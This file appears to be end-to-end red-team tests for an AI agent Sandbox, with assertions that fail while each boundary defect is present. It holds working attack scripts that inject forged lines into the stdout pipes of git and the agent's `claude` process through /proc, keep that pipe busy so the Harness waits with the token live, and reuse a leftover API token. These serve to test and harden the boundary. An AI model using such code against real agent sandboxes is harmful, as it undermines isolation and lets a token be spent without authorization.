// Validation of the red-team report of v0.12.0, track H (2026-12-20): the checks that track C left.
// The reach is track C's finding C-1: the guest agent runs as the seat's uid, so Workspace code of
// that uid can write into the stdout pipe of each process that the Harness starts in the Sandbox.
//
// Each `Then` states an invariant of the Sandbox boundary, so a scenario FAILS while its defect is
// present. Each step writes what it measured to `tmp/redteam-v0.12.0/H/live-<name>.json`.

import { Then, When } from "@cucumber/cucumber";
import assert from "node:assert/strict";
import { mkdirSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { setTimeout as sleep } from "node:timers/promises";
import { fileURLToPath } from "node:url";
import { kubectl, sandboxExec, startWt, toolResultWith, workspaceHarness, wsStatus } from "../../steps/kind.steps.ts";
import { E2EWorld } from "../../steps/world.ts";

const HERE = dirname(fileURLToPath(import.meta.url));
const ROOT = join(HERE, "..", "..", "..");
const OUT = join(ROOT, "tmp", "redteam-v0.12.0", "H");

function record(name: string, data: unknown): void {
  mkdirSync(OUT, { recursive: true });
  writeFileSync(join(OUT, `live-${name}.json`), `${JSON.stringify(data, null, 2)}\n`);
}

type ContainerStatus = {
  name: string;
  restartCount: number;
  state?: Record<string, unknown>;
  lastState?: { terminated?: { reason?: string; exitCode?: number; startedAt?: string; finishedAt?: string } };
};
type PodView = { status?: { phase?: string; reason?: string; containerStatuses?: ContainerStatus[] } };

async function podView(world: E2EWorld, pod: string): Promise<PodView> {
  return JSON.parse(await kubectl(world, ["get", "pod", pod, "-o", "json"])) as PodView;
}
const harnessOf = (p: PodView): ContainerStatus | undefined =>
  p.status?.containerStatuses?.find((c) => c.name === "harness");

async function harnessLogs(world: E2EWorld, pod: string, previous = false): Promise<string> {
  return kubectl(world, ["logs", `pod/${pod}`, "-c", "harness", ...(previous ? ["--previous"] : [])]).catch(
    (err: unknown) => `(no log: ${err instanceof Error ? err.message.slice(0, 200) : String(err)})`,
  );
}

type State = { measured: Record<string, unknown>; pod?: string; before?: ContainerStatus; handoffAt?: number };
const states = new WeakMap<E2EWorld, State>();
const stateOf = (world: E2EWorld): State => {
  let s = states.get(world);
  if (!s) states.set(world, (s = { measured: {} }));
  return s;
};

// ─── H-7: the output of the bundle step's git ────────────────────────────────

const SEED = "http://seed.jr2-e2e-seed.svc.cluster.local/app.git";
const CODER = "You are the coder.";
const QUICK = "You are the quick reviewer.";

/**
 * Workspace code, uid 1000, no program replaced. It reads /proc until a process whose arguments
 * hold `cat-file` and `--batch` lives (the bundle step's list of the small blobs), stops it, writes
 * one line into its stdout pipe, and lets it go on. The line is a header of `cat-file --batch` with
 * a negative size.
 */
const WATCHER = `
const fs = require("fs");
const LINE = "a blob -12\\n";
const log = (o) => fs.appendFileSync("/tmp/h7-watcher.log", JSON.stringify({ t: Date.now(), ...o }) + "\\n");
fs.writeFileSync("/tmp/h7-watcher.pid", String(process.pid));
log({ kind: "start", uid: process.getuid() });
const done = new Set();
let scans = 0;
for (;;) {
  scans++;
  for (const pid of fs.readdirSync("/proc")) {
    if (!/^\\d+$/.test(pid) || done.has(pid)) continue;
    let argv;
    try { argv = fs.readFileSync("/proc/" + pid + "/cmdline", "utf8").split("\\0"); } catch { continue; }
    if (!argv.includes("cat-file") || !argv.includes("--batch")) continue;
    done.add(pid);
    const o = { kind: "found", pid: Number(pid), argv0: argv[0], scans };
    try { process.kill(Number(pid), "SIGSTOP"); o.stopped = true; } catch (e) { o.stopped = "no: " + e.code; }
    try {
      o.status = fs.readFileSync("/proc/" + pid + "/status", "utf8").split("\\n").filter((l) => /^(Uid|PPid|State):/.test(l)).join("; ");
      o.fd1 = fs.readlinkSync("/proc/" + pid + "/fd/1");
      const fd = fs.openSync("/proc/" + pid + "/fd/1", "w");
      o.wrote = fs.writeSync(fd, LINE);
      fs.closeSync(fd);
    } catch (e) { o.wrote = "no: " + (e.code || e.message); }
    try { process.kill(Number(pid), "SIGCONT"); } catch {}
    log(o);
  }
}
`;

/** The coder's files: each is a blob of at most 1024 bytes, so the bundle step reads each with
 * `cat-file --batch`. Each holds lines of the header with the negative size, so the reader meets one
 * wherever the written line lands in the stream. */
const FILES = 2000;
const COMMIT = [
  "mkdir -p small",
  `node -e 'const fs=require("fs");for(let i=0;i<${FILES};i++)fs.writeFileSync("small/f"+i+".txt","x"+i+"\\n"+"a blob -12\\n".repeat(90))'`,
  "git add small",
  "git -c user.name=coder -c user.email=coder@jr2.test commit -qm 'small files'",
  'echo "h7-committed-$(git rev-parse HEAD)"',
].join(" && ");

When(
  "the coder commits small files and Workspace code waits for the bundle step's git, and the quick reviewer passes the commit",
  { timeout: 1_500_000 },
  async function (this: E2EWorld): Promise<void> {
    const provider = this.provider!;
    const branch = `fix-h7-${Date.now().toString(36)}`;
    await startWt(this, "handoff", { repo: SEED, branch, mode: "child" });
    await provider.release("bash", { command: COMMIT }, { saying: CODER, ms: 600_000 });
    const said = await toolResultWith(this, "h7-committed-");
    const head = /h7-committed-([0-9a-f]{40})/.exec(said)?.[1];
    assert.ok(head, `the coder committed: ${said.slice(0, 300)}`);
    const s = stateOf(this);
    const { pod } = await workspaceHarness(this);
    s.pod = pod;
    s.before = harnessOf(await podView(this, pod));
    // Workspace code: the watcher, as a process of the Sandbox that goes on after this exec.
    const who = await sandboxExec(this, [
      "sh",
      "-c",
      `id -u; cat > /tmp/h7-watcher.js <<'WATCHER_END'\n${WATCHER}\nWATCHER_END\nnohup node /tmp/h7-watcher.js > /tmp/h7-watcher.out 2>&1 < /dev/null & sleep 1; cat /tmp/h7-watcher.log`,
    ]);
    s.measured = { head, branch, sandboxPod: undefined, watcherStart: who.trim().split("\n") };
    await provider.release("finished", {}, { saying: CODER });
    await provider.release("looks_good", {}, { saying: QUICK });
    s.handoffAt = Date.now();
  },
);

Then(
  "the harness container of the parent's Custodian did not restart within {int} seconds of the Handoff",
  { timeout: 900_000 },
  async function (this: E2EWorld, seconds: number): Promise<void> {
    const s = stateOf(this);
    const pod = s.pod!;
    let after: ContainerStatus | undefined;
    let restartedAfterMs: number | undefined;
    let watcher: string[] = [];
    for (const deadline = s.handoffAt! + seconds * 1000; Date.now() < deadline; await sleep(1000)) {
      const view = await podView(this, pod).catch(() => undefined);
      after = view ? harnessOf(view) : after;
      if (after && after.restartCount > (s.before?.restartCount ?? 0)) {
        restartedAfterMs = Date.now() - s.handoffAt!;
        break;
      }
      const run = await wsStatus(this).catch(() => undefined);
      if (run && ["done", "failed", "error"].includes(run.status)) break;
    }
    watcher = (
      await sandboxExec(
        this,
        ["sh", "-c", "cat /tmp/h7-watcher.log 2>/dev/null; kill $(cat /tmp/h7-watcher.pid) 2>/dev/null || true"],
        undefined,
      ).catch((e: unknown) => `(no Sandbox: ${String(e).slice(0, 200)})`)
    )
      .split("\n")
      .filter(Boolean);
    await sleep(15_000);
    const later = await podView(this, pod).catch(() => undefined);
    const run = await wsStatus(this).catch((e: unknown) => ({ error: String(e) }));
    const previous = (await harnessLogs(this, pod, true)).split("\n").slice(-12);
    const current = (await harnessLogs(this, pod)).split("\n").slice(-8);
    s.measured = {
      ...s.measured,
      before: s.before,
      after,
      restartedAfterMs,
      later: later ? harnessOf(later) : undefined,
      podPhase: later?.status?.phase,
      watcher,
      run,
      harnessPreviousLogTail: previous.map((l) => l.slice(0, 400)),
      harnessLogTail: current.map((l) => l.slice(0, 400)),
    };
    record("h7-bundle", s.measured);
    assert.equal(
      restartedAfterMs,
      undefined,
      `the harness container restarted (${after?.lastState?.terminated?.reason}, exit ${after?.lastState?.terminated?.exitCode}) ${restartedAfterMs} ms after the Handoff: Workspace code wrote a line into the output of the bundle step's git`,
    );
  },
);

// ─── H-9, part 1, with the real guest agent ──────────────────────────────────

/**
 * Workspace code, uid 1000, stock image. It opens the stdout pipe of the Turn's `claude`, writes one
 * malformed message (L-4), and then one newline each 40 ms. It is not in the process group of
 * `claude`, so the Harness's SIGKILL of that group does not end it. It logs each second whether the
 * pipe still takes bytes (the guest agent still holds its read end: no `exit` was sent) and whether
 * `claude` lives. `EPIPE` says that the guest agent closed the pipe.
 */
const HOLDER = `
const fs = require("fs");
const log = (o) => fs.appendFileSync("/tmp/h9-holder.log", JSON.stringify({ t: Date.now(), ...o }) + "\\n");
let claude;
for (const pid of fs.readdirSync("/proc")) {
  if (!/^\\d+$/.test(pid) || pid === String(process.pid)) continue;
  try { if (fs.readFileSync("/proc/" + pid + "/cmdline", "utf8").split("\\0").includes("stream-json")) { claude = Number(pid); break; } } catch {}
}
if (!claude) { log({ kind: "no-claude" }); process.exit(1); }
const pgid = (p) => { try { return Number(fs.readFileSync("/proc/" + p + "/stat", "utf8").split(") ")[1].split(" ")[2]); } catch { return null; } };
const fd = fs.openSync("/proc/" + claude + "/fd/1", "w");
fs.writeFileSync("/tmp/h9-holder.pid", String(process.pid));
log({ kind: "opened", uid: process.getuid(), claude, claudePgid: pgid(claude), ownPgid: pgid(process.pid) });
fs.writeSync(fd, '{"type":"assistant","parent_tool_use_id":null,"redteam":"h9"}\\n');
log({ kind: "malformed-written" });
let wrote = 0, last = Date.now();
const alive = () => fs.existsSync("/proc/" + claude + "/cmdline") && fs.readFileSync("/proc/" + claude + "/status", "utf8").split("\\n").find((l) => l.startsWith("State:"));
setInterval(() => {
  try { fs.writeSync(fd, "\\n"); wrote++; } catch (e) { log({ kind: "pipe-closed", code: e.code, wrote }); process.exit(0); }
  if (Date.now() - last >= 1000) { last = Date.now(); let a; try { a = alive(); } catch { a = false; } log({ kind: "holding", wrote, claude: a || "gone" }); }
}, 40);
`;

/** One call of the Turn's model with the token that the tier's probe kept in the Sandbox. */
const SPEND = `
const fs = require("fs");
const token = fs.readFileSync(require("path").join(require("os").tmpdir(), "e2e-guest-token"), "utf8");
(async () => {
  const out = {};
  for (const [name, path, body] of [
    ["count", "/v1/messages/count_tokens", { model: process.argv[1], messages: [{ role: "user", content: "hi" }] }],
    ["message", "/v1/messages", { model: process.argv[1], max_tokens: 16, messages: [{ role: "user", content: "hi" }] }],
  ]) {
    try {
      const r = await fetch("https://model.jr2.internal" + path, { method: "POST", headers: { "x-api-key": token, "anthropic-version": "2023-06-01", "content-type": "application/json" }, body: JSON.stringify(body), signal: AbortSignal.timeout(20000) });
      out[name] = { status: r.status, body: (await r.text()).slice(0, 160) };
    } catch (e) { out[name] = { error: String(e.cause?.code ?? e) }; }
  }
  console.log(JSON.stringify(out));
})();
`;

type Spend = { count?: { status?: number; body?: string }; message?: { status?: number; body?: string } };
async function spend(world: E2EWorld): Promise<Spend> {
  return JSON.parse((await sandboxExec(world, ["node", "-e", SPEND, "claude-sonnet-5-5"])).trim()) as Spend;
}
async function holderLog(world: E2EWorld): Promise<Array<Record<string, unknown>>> {
  return (await sandboxExec(world, ["sh", "-c", "cat /tmp/h9-holder.log 2>/dev/null || true"]))
    .split("\n")
    .filter(Boolean)
    .map((l) => JSON.parse(l) as Record<string, unknown>);
}

When(
  "Workspace code writes a malformed message into the stdout pipe of claude, and then a newline each 40 ms",
  { timeout: 120_000 },
  async function (this: E2EWorld): Promise<void> {
    const s = stateOf(this);
    const { pod } = await workspaceHarness(this);
    s.pod = pod;
    s.before = harnessOf(await podView(this, pod));
    await sandboxExec(this, [
      "sh",
      "-c",
      `cat > /tmp/h9-holder.js <<'HOLDER_END'\n${HOLDER}\nHOLDER_END\nnohup node /tmp/h9-holder.js > /tmp/h9-holder.out 2>&1 < /dev/null & sleep 1`,
    ]);
    s.handoffAt = Date.now();
  },
);

Then(
  "within {int} seconds claude is ended, and the Custodian refuses the token of the Turn",
  { timeout: 900_000 },
  async function (this: E2EWorld, seconds: number): Promise<void> {
    const s = stateOf(this);
    const pod = s.pod!;
    const t0 = s.handoffAt!;
    const timeline: Array<Record<string, unknown>> = [];
    const sample = async (label: string): Promise<Spend> => {
      const sp = await spend(this).catch((e: unknown) => ({ error: String(e).slice(0, 200) }) as Spend);
      const holder = await holderLog(this).catch(() => []);
      const run = await wsStatus(this).catch(() => undefined);
      timeline.push({
        label,
        atSeconds: Math.round((Date.now() - t0) / 1000),
        token: sp,
        holderLast: holder.at(-1),
        run: run ? { status: run.status, value: run.value } : undefined,
      });
      return sp;
    };
    await sleep(15_000);
    await sample("15 s after the malformed message (SIGTERM at once, SIGKILL after 5 s)");
    await sleep(Math.max(0, t0 + seconds * 1000 - Date.now()));
    const atBound = await sample(`${seconds} s`);
    await sleep(60_000);
    await sample(`${seconds + 60} s`);
    const held = (await harnessLogs(this, pod)).split("\n");
    const ended = held.filter((l) => l.includes("claude-ended")).map((l) => l.slice(0, 300));
    const proxyHeld = (await kubectl(this, ["logs", `pod/${pod}`, "-c", "proxy"]).catch(() => ""))
      .split("\n")
      .filter((l) => l.includes("guest"))
      .slice(-6);
    // The control: Workspace code stops writing. The pipes are quiet, so the guest agent sends `exit`,
    // the Harness's wait ends, and the Turn goes on: it resumes `claude` once (ADR-0061), a new process.
    const CLAUDES =
      'const fs=require("fs");const o=[];for(const p of fs.readdirSync("/proc")){if(!/^\\d+$/.test(p))continue;try{if(fs.readFileSync("/proc/"+p+"/cmdline","utf8").split("\\0").includes("stream-json"))o.push(Number(p));}catch{}}console.log(JSON.stringify(o));';
    const claudes = async (): Promise<number[]> =>
      JSON.parse((await sandboxExec(this, ["node", "-e", CLAUDES])).trim()) as number[];
    const claudesBefore = await claudes().catch(() => []);
    await sandboxExec(this, ["sh", "-c", "kill $(cat /tmp/h9-holder.pid)"]);
    const stoppedAt = Date.now();
    let afterStop: Spend | undefined;
    let refusedAfterMs: number | undefined;
    let claudesAfter: number[] = [];
    for (const deadline = stoppedAt + 60_000; Date.now() < deadline; await sleep(500)) {
      claudesAfter = await claudes().catch(() => []);
      if (claudesAfter.length > 0) {
        refusedAfterMs = Date.now() - stoppedAt;
        break;
      }
    }
    afterStop = await spend(this).catch(() => undefined);
    const later = (await harnessLogs(this, pod)).split("\n").slice(held.length);
    s.measured = {
      holder: (await holderLog(this).catch(() => []))
        .filter((e) => e.kind !== "holding")
        .concat((await holderLog(this).catch(() => [])).filter((e) => e.kind === "holding").slice(-2)),
      timeline,
      harnessClaudeEnded: ended,
      harnessLogLinesWhileHeld: held.slice(-6).map((l) => l.slice(0, 300)),
      proxyGuestLines: proxyHeld,
      control: {
        what: "Workspace code stopped writing: the Turn went on, and the Harness resumed claude (a new process)",
        claudeProcessesWhileHeld: claudesBefore,
        claudeProcessesAfter: claudesAfter,
        resumedClaudeSeenAfterMs: refusedAfterMs,
        newHarnessLines: later.slice(0, 8).map((l) => l.slice(0, 300)),
        token: afterStop,
      },
      harness: harnessOf(await podView(this, pod)),
    };
    record("h9-real-guest", s.measured);
    assert.notEqual(
      atBound.message?.status,
      200,
      `${seconds} s after the Harness ended claude, proxy still serves the Turn's token (${JSON.stringify(atBound.message)}): Workspace code writes into the pipe, the guest agent sends no exit, and the Harness waits with the token live`,
    );
  },
);

/** The Turn ended (the Agent's terminal pick) while Workspace code writes into the stdout pipe of
 * `claude`: the guest agent sends no `exit` while the pipe is not quiet, and the Harness must
 * withdraw the Turn's token without that `exit`. A malformed message no longer ends `claude` (L-4:
 * the Harness drops it), so the Turn's own end is what makes the Harness end `claude` here. */
Then(
  "within {int} seconds the Custodian refuses the token of the Turn, while Workspace code still writes into the pipe",
  { timeout: 300_000 },
  async function (this: E2EWorld, seconds: number): Promise<void> {
    const s = stateOf(this);
    const t0 = Date.now();
    const timeline: Array<Record<string, unknown>> = [];
    let last: Spend = {};
    let refusedAt: number | undefined;
    for (const deadline = t0 + seconds * 1000; Date.now() < deadline; await sleep(3_000)) {
      last = await spend(this).catch((e: unknown) => ({ error: String(e).slice(0, 200) }) as Spend);
      const holder = await holderLog(this).catch(() => []);
      timeline.push({ atSeconds: Math.round((Date.now() - t0) / 1000), token: last, holderLast: holder.at(-1) });
      if (last.message?.status !== undefined && last.message.status !== 200) {
        refusedAt = Date.now() - t0;
        break;
      }
    }
    const holder = await holderLog(this).catch(() => []);
    s.measured = { afterTheTurnEnded: true, timeline, refusedAfterMs: refusedAt, holderEnd: holder.slice(-2) };
    record("h9-real-guest", s.measured);
    assert.ok(
      refusedAt !== undefined,
      `${seconds} s after the Turn ended, proxy still serves the Turn's token (${JSON.stringify(last.message)}); ` +
        `the holder: ${JSON.stringify(holder.at(-1))}`,
    );
    assert.equal(last.message?.status, 401, `the refusal is the withdrawn token's: ${JSON.stringify(last.message)}`);
  },
);

// ─── H-6, part 2: the conversations volume ───────────────────────────────────

/** In the `harness` container: the bytes under the conversations volume, by file name, and the
 * Harness's memory. */
const MEASURE = `
const fs = require("fs"), p = require("path");
const out = { bytes: 0, files: {}, rssKb: null };
const walk = (d) => { for (const e of fs.readdirSync(d, { withFileTypes: true })) { const f = p.join(d, e.name); if (e.isDirectory()) walk(f); else { const s = fs.statSync(f).size; out.bytes += s; out.files[e.name] = (out.files[e.name] || 0) + s; } } };
try { walk("/var/lib/jr2/conversations"); } catch (e) { out.error = String(e.code || e); }
for (const pid of fs.readdirSync("/proc")) {
  if (!/^\\d+$/.test(pid) || pid === String(process.pid)) continue;
  try { if (fs.readFileSync("/proc/" + pid + "/cmdline", "utf8").includes("main.ts")) out.rssKb = Number(/VmRSS:\\s+(\\d+)/.exec(fs.readFileSync("/proc/" + pid + "/status", "utf8"))[1]); } catch {}
}
try { const s = fs.statfsSync("/var/lib/jr2/conversations"); out.fsFreeMiB = Math.round((s.bavail * s.bsize) / 1048576); } catch {}
console.log(JSON.stringify(out));
`;

type Measure = { bytes: number; files: Record<string, number>; rssKb: number | null; error?: string };
async function measure(world: E2EWorld, pod: string): Promise<Measure | undefined> {
  try {
    return JSON.parse(
      (
        await kubectl(world, ["exec", `pod/${pod}`, "-c", "harness", "--", "/usr/local/bin/node", "-e", MEASURE])
      ).trim(),
    ) as Measure;
  } catch {
    return undefined;
  }
}

Then(
  "within {int} seconds the harness container did not restart, and the conversations volume holds less than {int} MiB",
  { timeout: 1_200_000 },
  async function (this: E2EWorld, seconds: number, mib: number): Promise<void> {
    const { pod } = await workspaceHarness(this);
    const first = harnessOf(await podView(this, pod));
    const started = Date.now();
    const samples: Array<Record<string, unknown>> = [];
    let peak: Measure | undefined;
    let restarted: ContainerStatus | undefined;
    let restartedAfterS: number | undefined;
    while (Date.now() - started < seconds * 1000) {
      const m = await measure(this, pod);
      if (m && (!peak || m.bytes >= peak.bytes)) peak = m;
      const view = await podView(this, pod).catch(() => undefined);
      const h = view ? harnessOf(view) : undefined;
      samples.push({
        at: Math.round((Date.now() - started) / 1000),
        diskMiB: m ? Math.round(m.bytes / 1048576) : null,
        rssMiB: m?.rssKb ? Math.round(m.rssKb / 1024) : null,
        restarts: h?.restartCount,
        phase: view?.status?.phase,
      });
      if (h && h.restartCount > (first?.restartCount ?? 0)) {
        restarted = h;
        restartedAfterS = Math.round((Date.now() - started) / 1000);
        break;
      }
      if (!view) break;
      await sleep(3000);
    }
    // After the restart: the volume outlives the container. What the new Harness holds, and the pod.
    const afterRestart = await measure(this, pod);
    await sleep(20_000);
    const later = await podView(this, pod).catch(() => undefined);
    const laterDisk = await measure(this, pod);
    const events = (
      await kubectl(this, [
        "get",
        "events",
        "--field-selector",
        `involvedObject.name=${pod}`,
        "-o",
        "custom-columns=R:.reason,M:.message",
        "--no-headers",
      ]).catch(() => "")
    )
      .split("\n")
      .filter((l) => /Evict|limit|OOM|BackOff|Killing|ephemeral/i.test(l))
      .map((l) => l.slice(0, 240));
    const run = await wsStatus(this).catch((e: unknown) => ({ error: String(e) }));
    const sent = (
      await sandboxExec(this, ["sh", "-c", "tail -n 3 /home/jr2/redteam.log 2>/dev/null || true"]).catch(() => "")
    )
      .split("\n")
      .filter(Boolean)
      .map((l) => l.slice(0, 200));
    stateOf(this).measured = {
      harnessBefore: first?.restartCount,
      restartedAfterSeconds: restartedAfterS,
      terminated: restarted?.lastState?.terminated
        ? { ...restarted.lastState.terminated, message: undefined, containerID: undefined }
        : undefined,
      terminatedMessageTail: (restarted?.lastState?.terminated as { message?: string } | undefined)?.message?.slice(
        -400,
      ),
      peakBeforeRestart: peak,
      afterRestart,
      later: {
        phase: later?.status?.phase,
        reason: later?.status?.reason,
        harness: later ? harnessOf(later)?.restartCount : undefined,
        disk: laterDisk,
      },
      events,
      samples: samples.filter((_, i) => i % 3 === 0 || i >= samples.length - 4),
      hostileProgramLogTail: sent,
      run,
    };
    record("conversations-volume", stateOf(this).measured);
    assert.equal(
      restarted,
      undefined,
      `the harness container restarted (${restarted?.lastState?.terminated?.reason}, exit ${restarted?.lastState?.terminated?.exitCode}) after ${restartedAfterS} s; the record of the Turn held ${Math.round((peak?.bytes ?? 0) / 1048576)} MiB on the conversations volume`,
    );
    assert.ok(
      (peak?.bytes ?? 0) < mib * 1048576,
      `the record of one Turn holds ${Math.round((peak?.bytes ?? 0) / 1048576)} MiB`,
    );
  },
);
